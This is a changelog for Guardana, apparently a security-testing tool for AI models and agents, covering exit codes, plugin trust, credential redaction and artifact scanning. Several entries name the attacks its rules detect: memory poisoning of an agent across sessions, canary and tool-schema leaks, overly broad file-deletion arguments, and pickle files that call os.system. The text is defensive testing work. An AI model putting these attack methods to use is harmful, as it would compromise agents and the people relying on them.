- **`monitor --max-cycles` exits with the worst outcome reached by any cycle.** It exits `1` for policy failure, `2` when nothing was verified or a cycle could not be compared, `6` or `7` for a stopped cycle, and `4` when the endpoint dropped one; a later cycle no longer turns an alert into exit `0`. `scan --write-baseline`, `baseline create` and `baseline update` write nothing when the gate refuses a run because nothing was verified, coverage fell short or a check did not run. They exit `2`, or `6`/`7` for a stopped run. Previously, a profile selecting no rules could write an empty baseline or delete every waiver as fixed with exit `0`. `run migrate` validates documents claiming the current schema before reporting that nothing needs doing. The exit-code page no longer claims `diff` reports `3` for an unreadable run.
- **The collector's rate limit now holds against invented tokens.** Each request is charged to its peer address until a route accepts its credential, so a new bogus token per request no longer gets a fresh allowance. The caller map is capped. `/stats` aggregates the newest 1,000 submissions, states that limit in `window`, and the dashboard shows it; previously it loaded the full history. `guardana-collector` listings escape control characters in submitted names, sources and finding fields.
- **Releases require successful CI for the published commit, and the Action fails on unfinished scans.** `release.yml` refuses a tag unless the `ci.yml` run for its commit succeeded. `scripts/release.py` pushes `main` without tags, creates the tag only after CI succeeds, and stages only files written by the release. The GitHub Action fails on every scan exit other than `0` or `1`, even with `fail-on-findings: false`, which waives findings only. The agent guard hook recognizes `git -C …` and `git -c …`; the setup gate requires the guard to be wired. The clean-install check no longer inherits `PYTHONOPTIMIZE`, which previously removed its own assertions.
- **`guardana diff` now reports findings whose files left the scan as regressions.** Previously, a pickle deleted, moved into `build/`, renamed or listed in `.guardanaignore` appeared RESOLVED and the comparison exited `0`. A saved file run now records every listed file. A finding or unverified check whose file the second run did not list becomes `left_scan`, a regression at any severity and confidence like `coverage_lost`; its detail names a matching exclude. Deleting the starter's pickle now yields `left_scan` and makes `diff` exit `1`. Its README explains why and points to `after.json` as evidence. A second run saved before this release has no listing and compares as before. The diff document is version 3 (`schemas/diff-v3.schema.json`).
- **Model files no rule reads now make a run indeterminate instead of clean.** Previously, `pytorch_model.bin` could pass while the same bytes in `model.pt` were flagged, and a TFLite file could appear in inventory without any rule reading it. `guardana.supply_chain.pickle_opcode` now reads every `.bin` that is a zip or pickle stream. Inventory lists a `.bin` as a model when its first bytes identify a zip, pickle, GGUF or GGML. Every observed model component that no running rule reads, including a TFLite file, produces an `unexamined_component` coverage shortfall and an `indeterminate` run (exit `2`). Exclude the file to proceed; the run records the exclude. A profile that omits a format's rule leaves that format unread. Rules read their own formats and call `RuleContext.examined(path)`; a file a rule reported on counts without that call. `.dill` is now listed as a pickle component.
- **`guardana diff` now refuses runs that recorded an error (exit `2`).** Previously, a run with a refused pack, a raised rule or an unreadable file could compare as complete, mark a missed finding resolved and exit `0`. Errors on either side now make the comparison incomplete. The reasons name their sources, as they do for a stopped run or unmet coverage.
- **Artifact rules now select file names regardless of case.** `guardana.supply_chain.remote_code_config` now reads `Config.JSON` as well as `config.json`; `guardana.supply_chain.chat_template` reads `Tokenizer_Config.json` and `Chat_Template.jinja`; and `guardana.supply_chain.malicious_dependency` reads `PIPFILE` and `Setup.py`. Previously, those names skipped checks that flagged the same files under their usual names. `guardana.supply_chain.hallucinated_package` treats a local `.pyi`, `.pyd` or `.so` module as local, as Python does, rather than reporting an unknown package. `helperlib.PY` remains unrecognized because Python matches the suffix exactly. A directory passed to `--contract` now loads `checkout.YAML`.
- **`guardana.testing.assert_target_conforms` now rejects file targets that filter suffixes by case.** It asks `iter_files` for the suffixes of up to five of the target's own files, in lowercase and capitals, and names each omitted file. The target scaffolded by `guardana new-pack` and the example prompt-library target previously filtered `.py` and every other suffix by exact case. Both now compare without case sensitivity, as `FileReader` documents. A third-party target with case-sensitive filtering now fails conformance.

## [0.33.0] - 2026-09-30 — plugin trust, offline first runs, artifact checks, and signed image provenance

### Changed — breaking

- **Commands now trust only Guardana's distributions by default (`--plugins builtins`), a breaking change.** An installed third-party pack is refused before it is imported, and the refusal is recorded as a `discovery` error. While any installed pack stays refused, every run under the default `fail_on_error` is `indeterminate` (exit `2`), whether or not it would have used the pack, and so is `rule test`; a coverage gap is never reported as a pass. Previously every command imported every installed entry point (`all`). To keep using a pack, admit it by name: `--plugins allowlist --allow-plugin <distribution>`, or state it once in a profile (`plugins: {mode: allowlist, allow: [<distribution>]}`) given with `--profile`; `--plugins all` restores the old behaviour. Whenever the unstated default refuses something, the command prints on stderr which distributions it refused and those three ways to admit them, whatever the gate says, so a team with `fail_on_error: false` sees that its run got narrower. Affected: a scan or probe in an environment with a pack installed, `pack validate` and `pack lock` for a pack author (`guardana new-pack` now prints the admitting flags), `pack lock --check` in CI, and images built on ours with a pack added. Not affected: the GitHub Action and the shipped images (built-ins only), and Python callers of `Registry.discover()`, which still load everything when they state no trust.

### Added

- **guardana.dev now serves the icons and `security.txt` requested by browsers and scanners.** `/favicon.ico` (16, 32 and 48 px), `/apple-touch-icon.png` and `/apple-touch-icon-precomposed.png` (180 px, square corners because iOS masks the icon itself) are rendered from `site/favicon.svg` by `scripts/generate_well_known.py` with the standard library only. `/.well-known/security.txt` (RFC 9116) takes its contacts from the "Reporting a vulnerability" section of `SECURITY.md`. Its `Expires` is generated: a release refreshes it to 180 days ahead once it is under 90 days away, and `--check` fails under 30 days or beyond a year. The check compares icons by pixels, so another zlib build does not make them stale.
- **Maintainers now have a first-run study kit and a generated measure.** `docs/maintainers/first-run-study.md` describes how the maintainer runs the five sessions F2 asks for and what a participant consents to. `docs/generated/first-run.md` is generated from `docs/maintainers/first-run-study.csv` by `scripts/first_run_measure.py` through `generate_docs.py`, and says "not measured" until five consented sessions are recorded. A row without consent, a name instead of `P1`…, or a finish the timings contradict is refused.
- **`guardana init --starter DIR` gives new users an offline first result.** It writes a small project with a planted pickle, its safetensors replacement and one local YAML check, and a README that walks through a failing scan (exit `1`), the fix, a saved run (`--format json --output`), `guardana diff` showing the finding resolved, `guardana doctor`, and `guardana rule test` before and after editing the check. Nothing needs an account, a key, a model or the network. `--starter` refuses a non-empty directory and a path given with it (exit `3`). `scripts/clean_install_check.py` runs the whole path in an empty environment.
- **`guardana doctor` shows what installed packs would execute.** It lists every third-party Guardana entry point, grouped by distribution with its version, group, entry-point name and the module `--plugins all` would import, marked loaded, refused or failed. It reads installed metadata without importing the entry points. A refusal is a warning that states what it does to the gate and how to admit the pack; an admitted pack that fails to import is a failure. It warns when a profile widens trust beyond the built-ins, and it gains `--allow-plugin`.
- **Profiles can set plugin trust for every command given the profile.** `plugins:` in `guardana.yaml` states the trust with `mode`, and `allow` for `allowlist`; a flag replaces it whole. `--plugins allowlist` without an `--allow-plugin` is refused (exit `3`), as the same shape is in a profile. `rules`, `taxonomy`, `target inspect`, `pack validate` and `pack lock` gain `--profile`, `config explain` shows the trust and whether it was stated, and `guardana.testing.assert_secure` honours it.
- **`scan` now identifies local endpoint rules it does not run.** When `rules.paths` or `--rules` loads endpoint rules, one stderr note says `scan` does not run them and points to `guardana probe` and `guardana rule test`.
- **Three recipes show how to run Guardana beyond the starter.** They cover your own project (`scan`), a run your application recorded (`analyze-trace`; grading answers you supply is a later roadmap item), and the application your users talk to (`probe`, which a bare model harness is not).

### Changed

- **Vulnerability reporters can expect a first response within 14 days.** `SECURITY.md` commits to that response for every vulnerability report.

### Fixed

- **Artifact rules now check model files regardless of extension case.** Previously, artifact rules selected files by a case-sensitive suffix while the inventory lowercased it, so `model.PKL`, `.Pt` or `.CKPT` holding a pickle that calls `os.system` was listed as an observed component, read by no rule, and passed with exit `0`; a corrupt `.ONNX` printed "No findings" instead of UNVERIFIED. Every rule's suffix selection now ignores case, and a test runs each built-in artifact rule over a capitalised copy of a file it flags. A `.pth` file, which the inventory lists as a PyTorch model, was read by no rule either; `guardana.supply_chain.pickle_opcode` now reads it like `.pt`.
- **`pack validate` and `pack lock` now stop before importing a refused pack.** Both previously read manifests through `importlib.resources`, which imports the package, before they checked for refusals, so `--plugins builtins` still ran a refused pack's `__init__`. Both now stop with exit `2` before reading any manifest when trust refused anything (`pack validate <manifest>` in that state moves from exit `3` to `2`), and `guardana.core.pack.discover_packs(trust)` never imports a refused entry point and returns what it refused.
- **Plugin distribution names now match the way pip compares them.** `--allow-plugin Acme_Rules` now admits `acme-rules`; the built-in set and profile `allow:` entries are compared the same way.
- **`plan` and `--target` now use structured refusal records for errors.** They no longer parse the refusal's wording; they read `Registry.refused`, a structured record of every refused entry point, and `plan` no longer suggests `fail_on_error: false` for a refusal.
- **Container image digests now have signed provenance attestations.** The release workflow previously pushed buildx's unsigned SBOM and provenance attestations only, so the documented `gh attestation verify oci://ghcr.io/guardana/guardana:0.32 --repo guardana/guardana` answered 404. Each image digest now gets a Sigstore-signed provenance statement pushed beside it.
- **`docs/threat-model.md` now identifies dashboard and signing gaps as residual risks.** T7 previously said the dashboard ships a restrictive Content-Security-Policy and is tested with a crafted payload; neither is true. T10 said tags and container images are signed; neither is. Both entries now state what ships and name the gaps as residual risk.

## [0.32.0] - 2026-09-30 — release gates, document digests, consistent run outputs, and detection limits

### Added

- **`--preset release` for release gates.** Like `ci`, it fails on a HIGH finding. A skipped selected check or one with no verdict leaves the run `indeterminate` (exit `2`): `fail_on_skipped` and `fail_on_inconclusive` are on, and `fail_on_error` stays on as in every preset. `guardana plan scan` and `plan probe` exit `3` if a rule would be skipped, a rule file or plugin failed to load, or no rule would run. Stderr says only the run can tell whether a check declines to a verdict. Presets cannot narrow rule selection. A chat endpoint skips every MCP rule, so `probe --preset release` is `indeterminate` against any single endpoint; `docs/profiles.md` describes the same bar using a `guardana.yaml` that selects rules the target serves. `scan --preset release` passes on this repository. The name is a CLI contract: presets name the moment a gate runs (`ci`, `pre-training`, `monitor`, `release`). Every `--preset` help lists names from the preset registry, and a documentation test pins each one-line list.
- **Generated detection limits by rule family.** `docs/generated/detection-limits.md` distinguishes built-in rules with a tested invariant, an invariant not yet sampled, or a heuristic lead, and lists framework entries relevant to each family without claiming coverage. Rules declare this with an optional `detection:` key (`invariant`, `heuristic`, default `undeclared`) or `RuleMeta.detection` (`guardana.core.safety.Detection`). Unknown values cause a load error. The key does not change the rule digest, so saved runs do not report a relabelled rule as changed. Every built-in declares a value; a test enforces this and rejects invariants graded by non-deterministic evaluators. "Tested" means the rule ships a finding and a clean sample it classifies correctly. `rules.json` and the rule explorer carry the value.

### Fixed

- **A trace's document digest covers its bytes, and a saved run records it.** Previously, the digest covered only the file name and size, so same-size edits kept the digest; saved documents carried none. `read_trace` hashes every byte in the same bounded parsing pass. The run document (schema 11, `schemas/run-v11.schema.json`) stores `run.target.document` as `{digest, kind, bytes}`. `digest` is SHA-256 over the first `bytes` bytes (`head -c <bytes> <file> | sha256sum`); `kind` is `content` for a whole file or `content_prefix` when the read ceiling stops first. `analyze-trace` and `import-observations` fill it, including for a custom trace target. The target fingerprint still covers only kind and reference. A schema-10 run migrates with `document: null`, meaning not recorded; no earlier run carried a document digest, so none is read as one. Imported observations hash raw bytes, so a CRLF file's digest matches `sha256sum`, and the read itself enforces the bound instead of a prior size check.
- **Every output agrees when a run does not pass.** The gate, four renderers and `plan` use one open-question list (`guardana.core.gate.OpenQuestion`); none renders clean when the saved gate is not `pass`. Previously, wholly ungraded measurements or a declined suite printed `✓ No findings.` and a successful SARIF invocation despite an `indeterminate` gate. SARIF gave no reason for a stopped run and marked an unverified check successful. Under a policy failing on skips, skipped rules looked clean except in the exit code. JUnit reads the run manifest. A `monitor` alert has no run document, so it renders with its recorded cycle gate (`Alert.gate`); a cycle refused only for a skip had printed `gate failed` above `✓ No findings.`. SARIF notification ids are `guardana.open_question.stopped`, `.nothing_measured`, `.suite_declined`, `.unverified` (a warning stating the recorded gate), `.skipped` and `.gate`. JUnit error testcases are `guardana.nothing_measured`, `guardana.skipped` and `guardana.gate`. One shared test renders every open question, stopped and interrupted runs, and a clean run through human, JSON, SARIF and JUnit under the default policy and release bar.
- **`plan` refuses a run whose rule uses an unconfigured evaluator.** At rule start, the run records `RuleLoadError: unknown evaluator` and is `indeterminate` under `fail_on_error`; the plan had listed unknown judge cost and exited `0`. The plan predicts the error using the run's wording. The run and plan share rule selection in `guardana.core.runner.select_rules`.
- `docs/profiles.md` documents `fail_on.fail_on_skipped`, which the profile reader already accepted.

### Changed

- **Python callers:** `Provenance.document` replaces the `document_digest` field, which remains a read-only property. It holds a `DocumentDigest` with `digest`, `kind` and `bytes`; `DigestKind` and `DocumentDigest` are exported from `guardana.core.trace` and `guardana.core.fingerprint`. `Provenance(document_digest=...)` raises `TypeError`; pass `document=DocumentDigest(...)`. `TargetIdentity.document` holds the same value.
- `RunPlan.skipped` holds `SkippedRule` records with the run's reason and detail instead of bare ids. `RunPlan.skipped_rule_ids` provides the ids; the plan JSON document is unchanged. `RunPlan.blockers(fail_on)` explains why a planned run cannot pass. `guardana.core.runner.capability_refusal` supplies capability-skip wording.
- **The roadmap targets 1.0 as its first goal.** One "Now" item per minor release from 0.32 to 0.39 (F6 spans two), a readiness release 0.40 and two release candidates at least two weeks apart lead to 1.0.0, targeted for the first quarter of 2027. External evidence drives the date more than code: five first-run users after F2, two teams in F6, and a recorded third-party customization. 1.0 freezes the public surface named in `RELEASING.md`. M1, the M3 measurement queries and "Later" follow in 1.x. Versioning the collector envelope separately from the run schema moves from M3 into the 1.0 criteria because 1.0 keeps the envelope stable. `docs/product-status.md` points to the plan instead of a nonexistent section.
- **The roadmap reflects the 0.31 direction audit.** Evidence and gate integrity (Q1) comes first: renderers agree on incomplete runs, trace digests cover content, a strict release preset gates runs, and a generated page states detection limits. Next come a starter with built-in trust (F2), the Python facade (F3), recorded answers (F5, moved up), the team's real application as the acceptance test (F6, absorbing M2 and M4 and piloting one live retrieval target), protocol conformance for both MCP revisions and A2A v1 (F7, new), and one redacted export with a webhook (F4, narrowed from general output plugins). M1 follows F5–F6; M3 waits for two teams to reproduce local results. The public extension-ID service is dropped. `docs/design/audit-0.31-direction.md` records the evidence, including code-checked claims and one refuted claim. No code changed.
- **guardana.dev links Guardana Control's website.** Because `control.guardana.dev` answers, the landing page's Control card and footer link there instead of saying the site is coming soon. Control's structured data names its site and latest release, `0.2.0-alpha`. `site/llms.txt` still points to Control's README because `control.guardana.dev/llms.txt` does not answer yet.

## [0.31.0] - 2026-09-30 — reply grading, redacted target URLs, and plans that catch run errors

### Added

- **`Exchange.graded_from` and `Exchange.graded_replies`.** An evaluator can distinguish replies under grade from earlier conversation. `graded_from` gives the index in `messages` where graded turns begin (default `0`, every reply); an index outside the conversation raises. `graded_replies` returns every assistant reply from that point, including blank ones, so turn numbers in a rationale match the conversation.

### Changed

- **A scenario step grades replies its grader has not yet read.** It grades replies since the last step graded by the same evaluator against the same expectation: its own reply and any earlier unread reply. Earlier turns remain context. A canary leaked at step one produces one finding, instead of another at every later step. A reply graded by a different evaluator is still read by the next canary. A top-level `expect` still grades every reply. `docs/writing-rules.md` has always said a step grades its reply; 0.30.0 made `canary` read every earlier turn at every step.
- **Suite cases and calibration rows grade only the model's reply.** A scripted assistant turn in a case's `input.messages` or a corpus row is no longer graded as the model's reply. Only the reply after the case's messages, or after the row's last user turn, is under grade.
- **`rules.paths` is read beside the profile, like `contracts:` and `calibrations:`.** Relative entries were read from the working directory. A committed profile therefore loaded rules from the repository root but loaded none from a hook or CI step in another directory. **Breaking** for a profile outside the repository root with rule paths relative to the root: rewrite them relative to the profile. If an entry exists only in the working directory, the warning names both paths. `rules.paths_exclude` is unchanged because it excludes scanned files.
- **Lock schema 2: `guardana pack lock` nests every digest under `digest:`.** Schema 1 wrote `<rule id>: <16 hex>`. Gitleaks' `generic-api-key` rule reports that shape when the id contains "secret" (`guardana.output.secrets`), turning a blocking secret-scan gate red on a file Guardana wrote. Rules and catalogues both nest now. A schema 1 lock is still read and checked; `pack lock --check` says to rewrite it. A lock newer than the build is refused with advice to upgrade, never to regenerate. Upgrade every Guardana that reads the lock together: 0.30 and older refuse a schema 2 lock and suggest regenerating it, which would write schema 1 again.
- **Maintainer scripts parse their arguments.** `release.py`, `clean_install_check.py`, `generate_sbom.py` and `image_smoke.py` print usage on `--help` and do nothing else. Before, `release.py --help` fetched from origin and ran the whole gate. CI's `test` job now runs `check_ops_catalogue.py` and `check_claude_setup.py`, which only `scripts/ci_local.sh` ran.

### Security

- **A credential in a target URL never reaches a saved run, a report or a message.** `probe --url 'https://host/v1?key=…'` wrote the key to the run document's `target.ref`, every skip `detail`, the SARIF `uri` and the collector `source`; endpoint errors printed it too. Every target ref and message now shows an http(s) URL without userinfo or fragment and with its query replaced by `[redacted:query:<digest>]`. If a `/`, `?` or `#` in a password cuts the host short, the URL appears as `[redacted:url:<digest>]`. An address that is not an http(s) URL is shown, if at all, without its query, fragment and userinfo. A URL with none of those parts appears byte for byte, so existing refs and finding fingerprints do not move. The digest keeps deployments that differ only by query apart; it does not hide a short or guessable value. That value belongs in an environment variable, never in a URL. `guardana.core.target.display_url` is the function; a third-party target whose `ref` holds a URL should build it with it.
- **The built-in endpoint transports refuse a URL that carries a credential.** `--url` with userinfo, a query or a fragment exits `3` from `probe`, `plan probe`, `target inspect`, `monitor` and `calibrate`; the message does not repeat the URL. None of these URLs worked: the transports appended their API path after the query, and urllib fails on userinfo instead of sending it. `--mcp` and adapter URLs refuse userinfo and keep a query, redacted wherever it appears. A judge endpoint under `evaluators:` that carries one is refused with its own message naming `api_key_env`. `--reporter` refuses a collector URL with userinfo before the run (exit `3`); before, the run finished and then crashed on it.
- **An MCP pin stores the cleaned server URL** and compares cleaned values on both sides. A pin written with a raw query URL still matches. Rewrite such a pin with `--write-mcp-pin` to remove the credential from the file.

### Fixed

- **Text checks read every model reply of an agent run.** `contains` with `contains_none` and `regex` with `must_match: false` fail if any reply under grade contains a forbidden string. Before, an agent could say it in step one, end with "Done.", and pass. `guard` classifies all non-blank replies under grade joined into one text, in one call, so planned judge cost is unchanged. `keyword` in an agent run passes a final refusal only if every earlier reply refuses too; otherwise it is `inconclusive`. In a scenario, it still grades the reply to its step. Checks of the answer (`contains_all`, `contains_any`, `regex` that must match, the answer evaluators) still read the final reply.
- **`dataset_integrity` counts only a commit SHA as a pin.** `revision=` pins data only as a 40-hex literal. A branch or tag literal, `None`, a variable, or `**kwargs` produces a LOW lead that names the cause; before, any `revision=` silenced the rule. The loader is also recognised through a local alias, annotated or not (`loader = datasets.load_dataset`), and `getattr(datasets, "load_dataset")`.
- **A crash exits `5` and an interrupt exits `7`, as `docs/exit-codes.md` always said.** Neither code was produced before: an uncaught exception printed a traceback and exited `1`, the code for a failed policy, while Ctrl-C exited `130`. The `guardana` entry point is now `guardana.cli.main:main`, which maps both. A crash prints one line naming the exception type. The traceback appears only with `GUARDANA_DEBUG=1`, because it can carry a URL or payload. Stopping `guardana monitor` with Ctrl-C now exits `7`. Row 7 of the table no longer promises partial evidence: nothing the command had not yet written is written afterwards.
- **`plan scan` and `plan probe` exit `3` when the run they describe could not pass.** A rule file that did not load previously left the plan printing a warning and "0 rule(s) would run" before exiting `0`, and the run then failed its gate. The plan now refuses when no rule would run, when a rule it would skip leaves the run indeterminate while `fail_on_skipped` is on, when a file under `calibrations:` would stop the run, or when the run would record an error before its first rule while `fail_on_error` is on. Those errors include a rule or entry point that did not load, a plugin refused by trust mode, a rule whose `expect:` its evaluator cannot grade, and a capability declared but not implemented. Stderr names each error and gives the remedy for refused plugins. The plan and run read these errors from one function. `plan scan --plugins disabled` now exits `3`. The JSON document is unchanged.
- **A rule directory with no rule file is an error.** A `rules.paths` entry or `--rules` directory with no `.yaml` or `.yml` file at its top level loaded nothing and recorded nothing. This included empty directories and directories with rules only in a subdirectory, so a run without the team's own checks read as complete. It is now a load error, which leaves the run indeterminate while `fail_on_error` is on, and the plan refuses it. Extensions match in any case.
- **`probe --mcp … --write-mcp-pin` against an unreachable server exits `4`** with one line and writes no pin. Before, it printed a traceback and exited `1`.
- **JUnit reports a stopped run as an error.** A run the budget or an interrupt cut short rendered `errors="0" failures="0"` when every check it reached passed, which dashboards read as a clean suite; the exit code (`6` or `7`) was right, the artifact was not. It now carries one `run stopped early` error naming the reason. SARIF already marked such a run `executionSuccessful: false`.
- **A stopped run's case count says where it ends.** The summary reads "N/M case(s) measured before the run stopped". A rule cut off by the budget counts only the cases it reached; "5/5 case(s) measured" had read as though every planned case was measured.

## [0.30.0] - 2026-09-26 — a run accounts for every suite case and every judge call

### Added

- **`tool_call` argument allowlist.** `allowed_argument_values: {tool: [exact values]}` fails a call to a listed tool if any string value, under any argument name, is outside the allowlist. `guardana.agent.tool_argument_scope` uses it and ships a clean fixture: deleting exactly the file named by the task passes; `/tmp/`, `/tmp/*.log`, `{file_path: "/tmp/*"}`, or an extra `{pattern: "*"}` fails.
- **`tool_call` payload proof.** `payload_marker`, with `delivered_by`, counts a delivery only if that tool's result contained the marker. `guardana.agent.memory_poisoning` declares one. A first session that saved an unrelated note therefore no longer makes a clean second session read as a robust model.
- **Mapping test for built-in rules.** A test fails the build if a built-in rule has no framework mapping.
- **`plan probe` prices judge calls.** Each judge under `evaluators:` has its own meter: verdicts graded (`Rule.graded_verdicts`, times K) × calls per verdict (`Evaluator.judge_calls_per_verdict`; `min_agreement` for `llm_judge` and `reference_judge`, which share a meter). A plan does not fit and exits `3` if a judge meter could exceed `max_requests`, or if judge cost is unknown while a judge is configured. Before, it reported `fits_budget: true` for a run that stopped with exit `6`. Rules or evaluators that do not declare judge cost are named, never counted as free.
- **`plan probe` takes probe's budget flags** (`--max-requests`, `--max-input-tokens`, `--max-output-tokens`, `--max-duration`), so the plan checks the ceilings the run will apply.
- **Judge usage in the saved run.** `usage.judge` records each configured judge's requests and tokens and whether its budget stopped the run. `run inspect` prints a `judge:` line for each judge. The field is `null` when nobody counted judge calls.
- **Extension declarations for cost.** `Evaluator.judge_calls_per_verdict` and `Rule.graded_verdicts` default to `None` (unknown) unless declared. Every built-in declares them, and a gate measures built-in rules against their declarations.

### Changed

- **Run schema 10** adds `run.usage.judge`. A schema-9 run migrates with `usage.judge: null`: not counted, never zero. **Plan schema 3** adds `judge_calls` (`null` for `plan scan`). Consumers validating against plan schema 2 must move to 3.
- **Judge failures name the judge.** If a judge cannot be reached or rejects a request, the run exits `4` and names its `evaluators:` block and URL without credentials, instead of blaming the target. A spent judge budget names the judge that stopped the run.
- **Two calibration files that record the same evaluator are refused** with exit `3`. Before, the later file silently won.
- **Framework mapping policy.** Built-in security rules map to a public framework in edition form. A team's own quality criteria (suites, local checks) need no public mapping. `CONTRIBUTING.md` states this policy; the loader already accepted a suite without `taxonomy`.
- **`tool_call` reads decoded argument values.** `forbidden_argument_values` matches substrings of decoded JSON values, never keys, so `["path"]` no longer fires on the key `path`. Every value of a repeated key counts. For a tool scoped by `allowed_argument_values`, an argument name that is not a plain identifier makes the call `inconclusive`. `canary_in_arguments` matches decoded keys and values, including a `\uXXXX`-escaped marker.
- **`tool_call` rules refuse a `delivered_by` that cannot carry a payload.** Validation applies at load and to a `TrajectoryRule` built in Python. It refuses an undeclared tool; a `memory: write` tool; a `memory: read` tool without `payload_marker`, or with a marker also present in `task` or `then`; a marker absent from every fixed `returns:` text; and a marker that overlaps the canary. A wrong-type `tool_call` field (`forbidden_tools: send_email` instead of a list, or `canary_in_arguments: "yes"`) is also refused at load; before, it was read as absent. A third-party rule with any of these stops loading.
- **A `memory: read` tool hands back the values each note saved**, rather than the raw JSON arguments the model passed. An argument name therefore cannot satisfy a payload marker. This also changes what the model reads on recall in an agent run.
- **A `regex` reply over 65,536 characters is `inconclusive`**, never truncated. Python's `re` has no match timeout, and `--max-duration` cannot interrupt a running search. The bound caps the input searched by a pattern; it is not a time bound. A pattern that backtracks (nested quantifiers or several `.*` in a row) can still run for a very long time on a crafted reply and hang, never pass.
- **`guardana.training.dataset_integrity` reports only Hugging Face `datasets.load_dataset`**, resolved through `import datasets`, `from datasets import load_dataset` (including aliases and `*`), and `datasets.load`. It no longer reports a local function named `load_dataset`.
- **Product status separates released from experimental behaviour.** Judge-graded suites (`answered`, `reference_judge`) and judge-error correction are experimental. Their behaviour, thresholds, and saved fields may change in a minor release.

### Fixed

- **A suite stopped by the budget keeps its accounting.** The saved run records it as declined and says how many cases were measured. JUnit reports it as an error, and the run still exits `6`. A suite that raised is recorded the same way. Before, a budget-stopped suite vanished from `run.rules` and JUnit, while the terminal counted only the cases reached as the whole suite.
- **A malformed judge block in `evaluators:` exits `3`** with one line from `probe`, `monitor`, `calibrate`, `plan probe`, and `rule test`, including a judge `endpoint` with an unsupported scheme, whose URL is printed without credentials. Before, it produced a traceback and exited `1`, the code for a failed policy.
- **`run inspect` counts repeated suites** alongside repeated rules in its trials line.
- **A migrated run says it was migrated.** Loading a schema 2–9 run previously left `migrated_from` unset. As a result, `run inspect` omitted its note that fields the old version never wrote are unknown, not zero.
- **An earlier-turn canary leak is a finding.** `canary` reads every assistant turn it receives, not just the last. Before, an agent that recited a marked tool schema while calling a tool and then said "Done." was graded clean.
- **A truncated agent run never grades `pass`**, regardless of evaluator; before, only `tool_call` checked truncation. If the final step is blank, the run has no reply to grade. It no longer grades an earlier step as the reply.
- **`calibrations:` paths resolve beside the profile**, like `contracts:`, so the same profile works from another working directory.
- **`guardana calibrate` against a judge that rejects the request exits `4`** with one line naming the judge endpoint, with credentials removed. Before, it produced a traceback. Nothing is recorded.
- **A calibration without per-class counts says why.** An entry recorded over verdicts with several assessor ids no longer asks for a rerun that could not add the counts.

## [0.29.0] - 2026-09-26 — quality suites gate versioned datasets on measured pass rates

### Added

- **Quality suites and datasets.** Declarative suite rules grade versioned JSONL datasets supplied by the team. Each case can run for repeated trials, with one assessment per trial.
- **Suite gates.** A suite passes, fails, or declines against a minimum pass rate and measured-case minimum. Judge-graded suites correct pass rates with qualifying calibration or decline.
- **Answer evaluators.** Added `answered`, `contains`, `exact_match`, `json_valid`, `regex`, and `reference_judge`.
- **Measurements and saved summaries.** `Verdict.measurement` carries evaluator values into assessments. Run schema 9 stores a suite summary with its rates, bounds, correction, and outcome.
- **Suite reports.** Human reports include a Measured block. JUnit emits one testcase per suite, with failures and declined suites represented separately.
- **Rebuilt guardana.dev.** A new landing page and documentation shell work from 360 px wide without sideways scroll. Documentation navigation folds into a menu under 980 px, and a dark scheme is available. IBM Plex is served locally; the Content-Security-Policy in `site/_headers` names no third-party host. The site runs no JavaScript, and CSS motion stops under `prefers-reduced-motion`. This addresses sideways scrolling on phones, documentation starting far below its navigation, and Google Fonts loading despite the no phone-home promise.
- **Static diagrams.** `mermaid` blocks render as static SVG in the site's fonts and colours, in light and dark, without a script. GitHub still renders the same blocks. `scripts/sitegen/diagram.py` supports a subset of flowchart syntax and fails the build on anything else. `scripts/sync_site.py` takes the landing page diagrams from those blocks, so the diagrams stay in sync. They cover how Guardana checks an AI system (`docs/how-it-works.md`), the five packages (`docs/architecture.md`), and Guardana beside Guardana Control (`docs/design/guardana-and-control.md`).
- **Schema URLs.** Every JSON Schema in `schemas/` is served at its `$id` URL, including `https://guardana.dev/schemas/run/v8.schema.json`, so validators can dereference a saved run's `$schema`. `llms.txt` lists the newest schema of each document.
- **Structured data.** The landing page includes JSON-LD `SoftwareApplication` and `FAQPage` data to describe the software and its questions.
- **Versioned visual system.** `/assets/brand/v1/` contains frozen tokens, fonts, a mark and a `SHA256SUMS` file. Changes are published as `v2` instead of editing `v1`, so existing references stay stable.
- **Guardana Control status.** guardana.dev identifies Control as a separate, independent alpha project and links `https://github.com/guardana/control`. Control's website is not live, so the site links none of it.

### Changed

- **Suite gate outcomes.** A failed suite fails the run (exit 1) whatever its severity. A declined suite, including one that raises before concluding, makes the run indeterminate (exit 2) regardless of `fail_on_error` or `fail_on_inconclusive`. A baseline waiver on a suite finding is honoured and remains visible in `waived`.
- **Judge budgets.** Judge calls count against run budgets on their own meter during `probe`, `monitor`, and `rule test`. An existing `llm_judge` or `guard` rule can now stop with exit 6 when `budgets.max_requests` is below its judge calls.
- **Measurement comparison.** `guardana diff` treats a changed measurement unit, direction, or threshold as incomparable and says so in its note.
- **Saved-run migration.** Runs are written at schema 9. Schema-8 runs migrate with `suite: null` on every rule. Migration refuses a schema 6–8 document when `run.rules` is missing or is not a list.
- **Corpus writing.** `guardana rule test --write-corpus` leaves suites out of the corpus.
- **Evaluator catalog.** `docs/generated/evaluator-catalog.md` lists `answered`, `contains`, `exact_match`, `json_valid`, `regex`, and `reference_judge`.
- **Suite interval.** The 95% Wilson interval at the mean replaced the t-interval after simulation. The t-interval collapsed to a point when every case agreed and missed the true rate from below in 3.1–20.1% of runs at pass rates 0.7–0.995; Wilson missed at most 0.1% per side.
- **Project boundary.** Guardana measures models, RAG pipelines and answers before release; Guardana Control supervises agents while they run. The independent projects meet only through published formats. `ROADMAP.md` "Next" now describes continuous re-verification instead of live intake of production traffic. `docs/design/guardana-and-control.md` supersedes `docs/design/production-intake.md` to reflect that boundary.
- **Shorter introductions.** `README.md`, `docs/how-it-works.md`, `docs/install.md` and the introductions of `docs/usage-*.md` are shorter. The README opens with a one-sentence definition of Guardana so readers can identify its purpose quickly.

### Fixed

- **Schema titles.** The `diff-v2` and `run-v6` titles now name their own versions instead of the previous versions.
- **Landing page version.** Structured data no longer stays at 0.26.1: `scripts/bump_version.py` rewrites it on every release so it matches the released version.

## [0.28.0] - 2026-09-25 — qualifying calibration corrects judge-graded trials rates

### Added

- **Per-class calibration.** `guardana calibrate` reports graded and
  inconclusive positives and negatives, sensitivity and specificity, and a
  `RATE CAVEAT:` when a class lacks enough graded samples or has too many
  abstentions. This shows whether a recorded measurement can support rate
  correction.
- **Judge identity and determinism.** Calibration records the assessor id and
  judge identity so a run can match the grader that produced its verdicts.
  `Evaluator.deterministic` and `Rule.deterministic` identify graders that need
  no judge-error correction.
- **Starter corpus hard cases.** The bundled corpus has 30 positives and 30
  negatives, including replies that challenge phrase matching. Its calibrations
  remain demonstrations and do not correct deployment rates.

### Changed
